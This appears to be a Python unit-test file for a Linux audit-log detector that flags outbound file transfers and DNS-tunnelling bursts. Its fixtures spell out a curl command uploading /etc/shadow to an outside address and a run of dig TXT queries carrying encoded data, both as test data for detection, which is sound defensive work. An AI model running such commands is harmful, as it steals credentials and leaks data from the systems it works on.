from ipaddress import IPv4Address
import unittest

from test_native_linux_audit import execve, line, observed, syscall
from oxmole.linux_transfer_audit import socket_peer, transfer_request


def address(ip, port):
    return (b"\x02\x00" + port.to_bytes(2, "big") + IPv4Address(ip).packed + bytes(8)).hex()


def fetch(source, *, dest="1.1.1.1", socket="1.1.1.1", success=True):
    exe = "/usr/bin/curl"
    endpoint = {"stamp": "1760000001.163", "serial": 28}
    return {"fetch": syscall(exe, tty="pts2"), "args": execve(["curl", "-T", source, "https://"+dest+"/"]),
            "net": syscall(exe, call=42, result=0 if success else -111, success="yes" if success else "no",
                           tty="pts2", **endpoint),
            "peer": line("SOCKADDR", "saddr="+address(socket, 443), **endpoint)}


class LinuxTransferAudit(unittest.TestCase):
    def test_public_outbound_operand_binds_exact_peer_isolated_from_background(self):
        captured = fetch("/etc/shadow")
        rows = observed(captured)
        self.assertEqual(rows["args"].corroborated_signals[0][0], "TA0010")
        self.assertIn("receipt", rows["args"].review_note)
        self.assertIn("peer", rows["args"].witnesses)
        for bad in (fetch("/etc/shadow", socket="8.8.8.8"), fetch("/etc/shadow", success=False),
                    fetch("/etc/shadow", dest="127.0.0.1", socket="127.0.0.1"),
                    {**captured, "duplicate": captured["peer"]},
                    {**captured, "net": {**captured["net"], "raw_text": captured["net"]["raw_text"].replace("ses=8","ses=9")}}):
            self.assertFalse(observed(bad))
        self.assertFalse(observed(fetch("/home/operator/report.csv"), False))
        self.assertTrue(observed(fetch("/home/operator/report.csv"))["args"].review_signals)

    def test_direction_flags_and_relative_cwd(self):
        self.assertIsNone(transfer_request("scp", ("scp", "user@1.1.1.1:/archive", "/home/operator"), "/"))
        self.assertIsNone(transfer_request("wget", ("wget", "https://1.1.1.1/news"), "/home/user"))
        self.assertIsNone(transfer_request("curl", ("curl", "-T", "../out", "https://1.1.1.1"), "/home/user"))
        self.assertIsNone(transfer_request("curl", ("curl", "-T", "file", "http://user@1.1.1.1"), "/home/user"))
        plan = transfer_request("wget", ("wget", "--post-file=Report.CSV", "https://1.1.1.1"), "/home/User")
        self.assertEqual(plan[-1], ("/home/User/Report.CSV",))
        for raw in ("0200", "invalid", address("1.1.1.1", 0), address("224.1.1.1", 53)):
            self.assertFalse(socket_peer(raw))

    def test_dns_sequence_needs_distinct_data_and_successful_socket_per_process(self):
        def burst(repeat=False, gap=False, missing=False):
            result = {}
            for i in range(7):
                pid = 200+i
                step = {"stamp": f"1760000001.{i}10", "serial": 3*i+1}
                net = {"stamp": f"1760000001.{i}20", "serial": 3*i+2}
                part = "aa"*12 if repeat or i<2 else f"{i:02x}"*12
                label = f"{i+(10 if gap and i>=3 else 0):04d}-{part}.audit.example"
                result["proc"+str(i)] = syscall("/usr/bin/dig", pid=pid, **step)
                result["cmd"+str(i)] = execve(["dig","@10.2.1.1",label,"TXT"], **step)
                result["net"+str(i)] = syscall("/usr/bin/dig", call=42, result=0, pid=pid, **net)
                if not missing or i!=3:
                    result["peer"+str(i)] = line("SOCKADDR","saddr="+address("10.2.1.1",53), **net)
            return result
        strong = [r for r in observed(burst()).values() if r.corroborated_signals]
        self.assertEqual([r.ident for r in strong], ["cmd0"])
        for bad in (burst(repeat=True), burst(gap=True), burst(missing=True)):
            self.assertFalse(observed(bad))
